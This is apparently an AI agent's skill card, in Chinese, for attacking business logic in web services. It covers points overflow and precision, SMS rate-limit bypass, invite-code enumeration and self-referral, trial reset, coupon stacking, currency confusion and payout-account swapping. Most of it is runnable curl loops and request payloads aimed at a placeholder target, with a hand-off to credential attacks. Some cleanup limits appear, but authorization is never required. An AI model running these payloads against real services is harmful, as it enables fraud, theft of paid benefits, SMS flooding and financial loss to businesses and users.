---
name: business-logic-misc
aliases: ["积分能刷成负数吗", "接口频控能不能绕", "邀请码自己刷奖励", "试用能无限续吗"]
description: >-
  积分 / 频控 / 邀请 / 试用四类非资金权益的工序卡。触发：接口出现 points / score / integral / credits /
  balance / exp / level；或同一动作有「每日 N 次 / 每分钟 N 次」限制；或页面有邀请码、邀请链接、
  邀请奖励、好友返利；或注册即送试用/N 天免费/首单立减。产出：负数与溢出、精度、频控缺口、邀请裂变
  四条各自的可量化结论 + 权益净增的独立读点对照。
group: biz
chain_stage: ② 互联网资产权限·权益面
absorbed:
  - business-logic-attack §Phase 0 攻击面 / §1.2 数量篡改 / 积分余额段
  - business-logic-testing §五 积分/优惠/抽奖滥用 / §十 整数溢出与精度 / §六 风控对抗
  - hunt-business-logic
  - offensive-business-logic
version: 1.0.0
---

# 非资金权益逻辑（负数溢出、精度、频控、邀请裂变、试用）

## 一、触发信号

- 字段：`points / score / integral / credits / balance / coin / bean / exp / growth / level / quota / limit / remain_times`。
- 接口：`/points/exchange`、`/points/transfer`、`/sign/in`、`/task/complete`、`/invite/bind`、`/invite/reward`、`/trial/start`、`/sms/send`、`/comment/post`。
- 文案：`每日上限`、`操作过于频繁`、`已领取`、`邀请码不存在`、`试用已结束`、`今日已达上限`。
- 数量型参数可被直接改（`num / count / times / quantity`）且服务端拿它做加减法；邀请码是短数字/自增/可猜格式；试用按 `email / phone / deviceId / 身份证` 之一判重，没有多字段联合。

## 二、判据（权益必须净增且可核验）

| 级别 | 门槛 | 记什么 |
|---|---|---|
| `logic-confirmed` | 权益**净值**增加且两个独立读点一致：① 积分余额 + 兑换/流水记录同时体现 ② 频控被绕过时**确实发生了超过阈值的动作**（30 条短信真发出 / 第 11 条评论真落库）③ 邀请裂变产生可归属的真实奖励（被邀请账号真实存在且奖励已入账） | 操作前后余额 JSON、流水号、阈值与实际次数、被邀请账号 id |
| `logic-unverified` | 接口 200 且回显成功，但余额/流水未变；或只在自己前端 store 里变了 | 只进台账，不进报告 |
| `logic-hint` | 错误码/文案随参数变化（`次数不足`→`参数错误`、`邀请码格式不正确`），或精度丢失可观察（0.001 被吃掉），但没有净增 | 记码分布与阈值线索 |
| `false-positive` | ① 奖励是自己注册的号发给自己的号（自助注册刷自己，`self_created=true` 只留痕不计分）② 余额增量来自**活动配置**而非绕过（后台本来就有该额度）③ 频控没被绕过，只是「被拦后返回 200 但没执行」 | 写明排除依据 |

硬门槛：**权益要能落到「净值 +N」**，且 N 能在流水里点到具体一条。数不清的（「好像多了」）一律 `unverified`。

## 三、命令

### 3.1 负数与整数溢出
```bash
for n in -1 -0.01 -100 0 0.001 2147483647 2147483648 4294967295 9223372036854775807 9223372036854775808 1e18 -9223372036854775808; do
  printf 'n=%-22s ' "$n"
  curl -s -o /tmp/pts.json -w '%{http_code} ' -X POST 'https://<TARGET>/api/points/exchange' \
    -H "Authorization: Bearer <TOKEN>" -H 'Content-Type: application/json' -d "{\"goods_id\":<GID>,\"num\":$n}" 2>/dev/null
  jq -rc '{code,msg,left:(.data.points//.data.balance)}' /tmp/pts.json 2>/dev/null || echo
done
curl -s 'https://<TARGET>/api/user/points' -H "Authorization: Bearer <TOKEN>" | jq -c '.data'
curl -s 'https://<TARGET>/api/points/log?page=1&limit=20' -H "Authorization: Bearer <TOKEN>" | jq -r '.data.list[]?|"\(.change) \(.reason)"'
```
溢出判据：`2147483648` 与 `2147483647` 的**余额结果不同**（int32 回绕成负数/极小值）⇒ 服务端用 32 位整型算积分。余额变负后往往还能继续消费（负数 + 消费 = 正数），这是最值钱的一条链。

### 3.2 精度与取整方向
```bash
for n in 0.1 0.001 0.004 0.005 0.009 0.999 1.005 99.995 '"0.001"'; do
  curl -s -X POST 'https://<TARGET>/api/points/consume' -H "Authorization: Bearer <TOKEN>" -H 'Content-Type: application/json' \
    -d "{\"n\":$n}" | jq -rc --arg n "$n" '{in:$n, out:(.data.consumed//.data.deduct//"-"), left:(.data.points//"-"), msg}'
done
for i in $(seq 1 100); do curl -s -o /dev/null -X POST 'https://<TARGET>/api/points/consume' \
  -H "Authorization: Bearer <TOKEN>" -H 'Content-Type: application/json' -d '{"n":0.001}'; done
curl -s 'https://<TARGET>/api/user/points' -H "Authorization: Bearer <TOKEN>" | jq -c '.data'
```
`out`（服务端记的扣减）与 `in` 不一致即为精度缺口。`in=0.001, out=0` 连续 100 次都不扣 ⇒ 免费获得服务 100 次。

### 3.3 频控缺口（五道门，逐个试）
```bash
BASE='https://<TARGET>/api/sms/send'; P='{"phone":"<PHONE>"}'
for i in $(seq 1 15); do curl -s -o /dev/null -w "$i:%{http_code} " -X POST "$BASE" -H 'Content-Type: application/json' -d "$P"; done; echo   # ① 找阈值
for i in $(seq 1 15); do curl -s -o /dev/null -w "$i:%{http_code} " -X POST "$BASE" -H "X-Forwarded-For: 10.9.$i.7" \
  -H "X-Real-IP: 10.9.$i.7" -H 'Content-Type: application/json' -d "$P"; done; echo                                        # ② 换源 IP
for p in '/api/sms/send' '/api/sms/send/' '/API/SMS/SEND' '//api/sms/send' '/api/sms/send.json' '/api/./sms/send' '/api/sms%2Fsend'; do
  printf '%-22s ' "$p"; curl -s -o /dev/null -w '%{http_code}\n' -X POST "https://<TARGET>$p" -H 'Content-Type: application/json' -d "$P"; done   # ③ 路径变体
curl -s -X POST "$BASE" -H 'Content-Type: application/json' -d '{"phone":"<PHONE>","phone":"<PHONE2>"}'                    # ④ 重复键
for ph in '<PHONE>' '+86<PHONE>' ' <PHONE>' '86<PHONE>' '<PHONE>\u200b'; do printf '%-18s ' "$ph"       # ⑤ 号码归一化变体
  curl -s -o /dev/null -w '%{http_code}\n' -X POST "$BASE" -H 'Content-Type: application/json' -d "{\"phone\":\"$ph\"}"; done
```
判据：任一维度让第 16 次仍回 200 且**短信真发出**（接码 `<COLLAB>` 或自己号收到 + 目标侧流水 +1）⇒ 缺口 `confirmed`；只回 200 但没发出 ⇒ `hint`。

### 3.4 邀请裂变（自邀 / 环 / 码枚举 / 越权读）
```bash
MYCODE=$(curl -s 'https://<TARGET>/api/invite/info' -H "Authorization: Bearer <TOKEN>" | jq -r '.data.code')
curl -s -X POST 'https://<TARGET>/api/invite/bind' -H "Authorization: Bearer <B_TOKEN>" \
  -H 'Content-Type: application/json' -d "{\"code\":\"$MYCODE\"}" | jq -c '{code,msg}'          # ① 自邀
curl -s -X POST 'https://<TARGET>/api/invite/bind' -H "Authorization: Bearer <A_TOKEN>" \
  -H 'Content-Type: application/json' -d "{\"code\":\"<B_CODE>\"}" | jq -c '{code,msg}'         # ② 环 A↔B
for c in 100001 100002 100003 100004; do printf '%s -> ' "$c"                                   # ③ 码枚举
  curl -s "https://<TARGET>/api/invite/check?code=$c" | jq -rc '{exists:(.data.exists//.code),msg}'; done
curl -s 'https://<TARGET>/api/invite/members?page=1&limit=50' -H "Authorization: Bearer <TOKEN>" | jq -c '.data|{total,first:(.list[0]//{})}'  # ④
curl -s 'https://<TARGET>/api/invite/reward' -H "Authorization: Bearer <TOKEN>" | jq -c '.data'
```
`③` 若未注册码与已注册码可区分且码是连号 ⇒ 可批量生成有效邀请关系；`④` 换 `uid` 能看别人下级 ⇒ 转 `idor-bola`。

### 3.5 试用滥用（重置判重维度）
```bash
for e in '<MAIL>' '<MAIL>+1@x.com' '<MAIL>.a@x.com' 'A<b>@X.com'; do printf '%-22s ' "$e"
  curl -s -o /dev/null -w '%{http_code}\n' -X POST 'https://<TARGET>/api/trial/start' -H 'Content-Type: application/json' -d "{\"email\":\"$e\"}"; done
for d in dev-001 dev-002 dev-003; do curl -s -X POST 'https://<TARGET>/api/trial/start' -H "Authorization: Bearer <TOKEN>" \
  -H "X-Device-Id: $d" -H 'Content-Type: application/json' -d '{}' | jq -rc '{code,msg,end:(.data.expire_at//"-")}'; done
curl -s -X POST 'https://<TARGET>/api/trial/start' -H "Authorization: Bearer <TOKEN>" -H 'Content-Type: application/json' \
  -d '{"expire_at":"2099-12-31T23:59:59Z","days":3650}' | jq -c '.data'     # 结束时间是否可由客户端决定
```

### 3.6 权益净增的三向自证
```bash
B=$(curl -s 'https://<TARGET>/api/user/points' -H "Authorization: Bearer <TOKEN>" | jq -r '.data.points'); ...执行一次攻击动作...
A=$(curl -s 'https://<TARGET>/api/user/points' -H "Authorization: Bearer <TOKEN>" | jq -r '.data.points')
L=$(curl -s 'https://<TARGET>/api/points/log?page=1&limit=1' -H "Authorization: Bearer <TOKEN>" | jq -r '.data.list[0].change')
printf 'before=%s after=%s delta=%s log_head=%s\n' "$B" "$A" "$((A-B))" "$L" | tee <RUN>/06-logic/delta.txt
```
`delta` 与 `log_head` 必须同号同值；不同 ⇒ 有个读点是缓存，换读点复核。

### 补充：hunt-business-logic 的可执行细节

**验证闸门只在 UI（最便宜的一类真洞）**：注册后不做邮箱/手机验证，直接打「验证后才该可用」的接口；成功 = 闸门是纯前端。

```bash
curl -s -X POST "https://<TARGET>/api/monitoring/enable" -H "Cookie: session=<未验证会话>" \
  -H 'Content-Type: application/json' -d '{"email":"victim@example.com"}'
# 验证 token 跨账号重放：A 的合法 token + B 的邮箱
curl -s -X POST "https://<TARGET>/verify" -d 'token=<A_VALID_TOKEN>&email=b@example.com'
```

**Webhook/回调的判法是两步，不是一步**：① 先发**空签名/缺签名**的伪造成功通知，看服务端到底有没有校验（改过 payload 通过 ≠ 有效校验）；② 再**原样重放**一条捕获到的合法回调，看有没有幂等/防重放——两条都过才算「回调可伪造」。

```bash
curl -s -X POST "https://<TARGET>/payment/callback" -H 'Content-Type: application/json' \
  -d '{"status":"success","amount":"0.01","order_id":"<OID>","transaction_id":"fake-txn"}'
```

**状态机降级 → 回到可编辑态**：先 `PUT /api/order/<OID> {"status":"draft"}`，成功后再 `PUT /api/order/<OID> {"items":[{"id":"tv","price":1}]}`；跳过支付步则试 `POST /api/order/confirm {"cartId":"current","paymentRef":"<已支付老单的 paymentRef>"}`。

**信任客户端金额的三处证据**：body 里出现 `price/total/tax/shipping/amount` 可写；JS 里 `grep -iE '(price|amount|total|cost)\s*[=*+]' app.js` 能看到前端自算；服务端从不回查商品库（改 `price:0` 仍发货即证）。

**找没被 UI 调用的端点**（逻辑洞常藏在里面）

```bash
diff <(curl -s https://<TARGET>/main.js) <(curl -s -H "Cookie: <C>" https://<TARGET>/main.js)   # 登录后 bundle 多出的路由
grep -E '(isAdmin|isInternal|featureFlag|debug)' bundle.js
curl -s https://<TARGET>/api/openapi.json | jq '.paths | keys'
curl -s https://<TARGET>/robots.txt | grep -iE 'disallow|allow'
curl -s https://<TARGET>/sitemap.xml | grep -iE 'employee|internal|staff|admin'
```

**量化与报告口径（决定这条洞值多少钱）**：单次执行收益 × 可放大次数 × 可重复窗口；报告写「未授权用户可 0 元下单实物商品」「可对任意邮箱开启监控（不需拥有该邮箱）」这种具体句，写「流程看起来有问题」直接判无效；复现步骤必须 10 分钟内能从头跑通。

### 补充：offensive-business-logic 的可执行细节

**一次把所有路径 × 方法打一遍（直接端点调用，绕开前端按钮）**

```bash
for path in $(cat paths.txt); do for v in GET POST PUT PATCH DELETE OPTIONS; do
  printf '%-7s %-40s ' "$v" "$path"
  curl -s -o /dev/null -w '%{http_code}\n' -X $v -H "Authorization: Bearer $T" "https://<TARGET>$path"
done; done | grep -vE ' (401|403|404) '
```

**优惠券矩阵（比撞金额更高产）**

```http
POST /api/cart/coupon {"code":"SAVE50"}      # 连打两次 → 是否叠加
POST /api/cart/coupon {"code":"save50"}      # 大小写算第二个槽？
POST /api/cart/coupon {"code":"SAVE50 "}     # 尾空格再一个槽？
POST /api/cart/apply-coupon {"code":"FREEMOUSE","appliedTo":"macbook"}   # 跨商品套用
POST /api/admin/coupon {"code":"X","percent":-50}                        # 负折扣 = 反向加钱（后台可达时）
POST /api/cart/coupon {"code":"BLACKFRIDAY","appliedAt":"2023-11-25T00:00:00Z"}   # 过期券改时间
```

**币种混淆与 SKU 换价**：`{"amount":100,"currency":"JPY"}`（≈$0.65 买 $100 商品）、`"VND"` 更狠、`"BTC"` 视实现可能按 1:1；`POST /api/cart/add {"sku":"pen"}` → `PUT /api/cart/items/<id> {"sku":"macbook"}`（价格是否跟着旧 SKU 走）。

**退款与出款面**：超额退款 `{"amount":99999}`；退到 store-credit（可转让/转卖）而非原卡；payout 账号竞态——`PUT /api/payout-account {"iban":"<ATTACKER>"}` → `POST /api/withdraw {"amount":1000}` → 改回原 IBAN（审计前回滚，报告里写明还原动作）。

**角色/租户边界（last-wins 解析器）**

```http
role=user&role=admin                      # 表单重复键，取最后一个
{"role":"user","role":"admin"}            # JSON 重复键
{"amount":100,"tenantId":"victim-corp","billTo":"attacker"}     # 记到别人账上
{"email":"x@y.com","isAdmin":true,"credits":10000}              # 批量赋值
POST /api/projects/PUBLIC/share-token → GET /internal-only-data?token=...   # 分享 API 绕数据 API 的角色检查
```

**并发放大**：单包多请求（HTTP/2 单 TCP 段发完所有请求尾帧）并发 30 次「兑换 $10 礼品卡」，全部读到余额 $10 → 入账 $300；`race-condition` 卡里有完整打法，这里只负责「找到一次性动作」。

**试用/推荐别名（同一人 = 多个"新用户"）**：`a+1@gmail.com`、`a+2@gmail.com`、`a.t.t.acker@gmail.com`（Gmail 忽略点号）、`attacker@googlemail.com`；手机侧用可回收 VOIP 号；移动端清存储改设备指纹。

**订阅/配额（一次周期内反复吃额度）**：降级到 free 后 premium 导出仍能用（flag 缓存）；`pro → free → pro` 让配额在周期内累加（1000→0→再 +1000 = 2000）；`POST /api/addons {"id":"extra-storage"}` 连打看是叠加容量还是重复计费。时间面再补两发：`Date: Wed, 01 Jan 2020 00:00:00 GMT` / `X-Request-Time: 1577836800` 看服务端是否信客户端时间。

**节奏（5 天版）**：D1 画 3 条资金流的状态机 → D2 每个状态列「UI 做什么 / API 允许什么」→ D3 单轴测试（金额、角色、重放、币种）→ D4 所有一次性动作上并发 → D5 组合串联并量化。每条发现按 `前置条件 → 精确请求序列 → 状态变化 → 单次资金影响 → 放大系数` 写。

### 补充：offensive-api-abuse 的可执行细节

> 源卡 `hermes-skills/security/offensive-api-abuse/SKILL.md`（22383 B）已并入本卡；以下是从该卡命令面提炼的可执行细节。

**Undocumented Endpoint Discovery**

```bash
# Parameter discovery with Arjun
arjun -u "https://target.example.com/api/v1/users" -m GET \
  --headers "Authorization: Bearer $TOKEN" -t 10
arjun -u "https://target.example.com/api/v1/users" -m POST \
  --headers "Authorization: Bearer $TOKEN" -t 10

# ParamSpider for URL parameter mining from web archives
paramspider -d target.example.com --exclude woff,css,js,png,svg,jpg,gif
```

**API Key Leakage Patterns**

```bash
# Search public repositories for leaked keys
gh api search/code -q '.items[] | {repo: .repository.full_name, path: .path}' \
  --method GET -f "q=org:target-org api_key OR apikey OR api-key OR secret_key"

gh api search/code -q '.items[] | {repo: .repository.full_name, path: .path, url: .html_url}' \
  --method GET -f "q=org:target-org AKIA OR sk_live OR rk_live"
```

**Pagination Exploitation**

```bash
# Probe pagination boundaries and abuse page size
curl -s -H "Authorization: Bearer $TOKEN" \
  "https://target.example.com/api/v1/users?page=1&per_page=1" | \
  jq '{total: .total, total_pages: .total_pages, current_page: .page}'

curl -s -H "Authorization: Bearer $TOKEN" \
  "https://target.example.com/api/v1/users?page=1&per_page=999999" | jq 'length'

curl -s -H "Authorization: Bearer $TOKEN" \
  "https://target.example.com/api/v1/users?page=-1&per_page=100" | jq .
```

## 四、升级路径

| 拿到什么 | 下一步 | 交给谁 |
|---|---|---|
| 积分可无限刷 | 找兑换面（实物/提现/卡券）变现，算单次收益 | `payment-integrity` 或报告 |
| 整数溢出导致余额回绕 | 立刻停手，只记数值与复现条件 | 报告，业务方修 |
| 频控绕过（短信真发出） | 转撞库/枚举放大（成本从 1/分钟 变 1/秒） | `credential-attack` |
| 邀请码可枚举 + 奖励可刷 | 单奖励 × 可注册数 = 批量收益上限 | 本卡 §3.4，出结论 |
| 试用可无限重置 | 是否等同免费获取付费服务，折算金额 | 报告 |
| 被邀请人列表可越权读 | 对象级越权 | `idor-bola` |

## 五、常见假阴性（最容易判成「逻辑没问题」）

1. **号码归一化双向误判**：`+86<PHONE>` 若被服务端归一化，你看到「同一号能再发一次」就以为绕过成功，其实网关按归一化后的号限流、短信根本没发。判据必须落到**短信实际发出**，只看 HTTP 码会两头错。
2. **精度缺口被 0 掩盖**：`0.001` 被吃掉后服务端记 `0`，余额不变，你以为「参数非法被拒」。要看响应里 `consumed/deduct` 是不是 `0` 且**返回成功**——成功且扣 0 = 洞。
3. **频控在网关层不在应用层**：改 body/参数永远无效。判据：`429` 带 `X-RateLimit-*`/`Retry-After` ⇒ 网关，去试 §3.3 的 IP 与路径变体；文案是中文业务词（`操作过于频繁`）⇒ 应用层，去试账号维度/参数变体。
4. **奖励异步发放**：邀请奖励走定时任务，看余额要等 5–30 分钟。`invite/reward` 这类专用接口往往直接读待发队列，比余额准。
5. **试用按设备指纹判重**：改 email 无效不是打不动，是判重维度不在 email。抓注册/试用请求里所有可疑头（`X-Device-Id`、`deviceFingerprint`、`fingerprint`、`X-Client-Id`）逐个换。
6. **积分有多个池**：`points`（可用）、`frozen_points`（冻结）、`total_points`（累计）、`exp`（经验）—— 你改了不可用的那个池，看着没变。把响应里所有含 point/score/credit 的字段列全。
7. **自己注册的号给自己刷**：这不算拿到权益（`self_created`），只能写「逻辑允许自邀」这个事实，不能写「已刷到 N 积分」。区分「逻辑缺陷」与「已获利」。

## 六、清理与留痕

- 刷出来的积分/券/试用额度**不消费、不变现**，留下 `delta.txt` 与流水号即可（变现会把证据变成损失）。
- 批量注册用于验证裂变的账号：列成表（`uid` + 注册时间 + 邀请码 + 用了哪个变体）交业务方清理，不自行删号。
- 短信类测试控制在 30 条以内并记录每条发送时间（可被运营商账单核验），超过就停、改用接码 `<COLLAB>`；邀请关系图（`A → B → C` + 奖励金额与入账时间）是报告里最有说服力的一页。

## 七、与相邻卡的分工

本卡只管「非资金的权益运算与次数闸门」。钱/币种/退款交 `payment-integrity`；同时到达交 `race-condition`；订单生命周期交 `order-state-machine`；被邀请人列表越权读交 `idor-bola`；绕过频控后要枚举账号交 `credential-attack`。本卡不做整表拖库，也不评估业务上「该不该有奖励」。
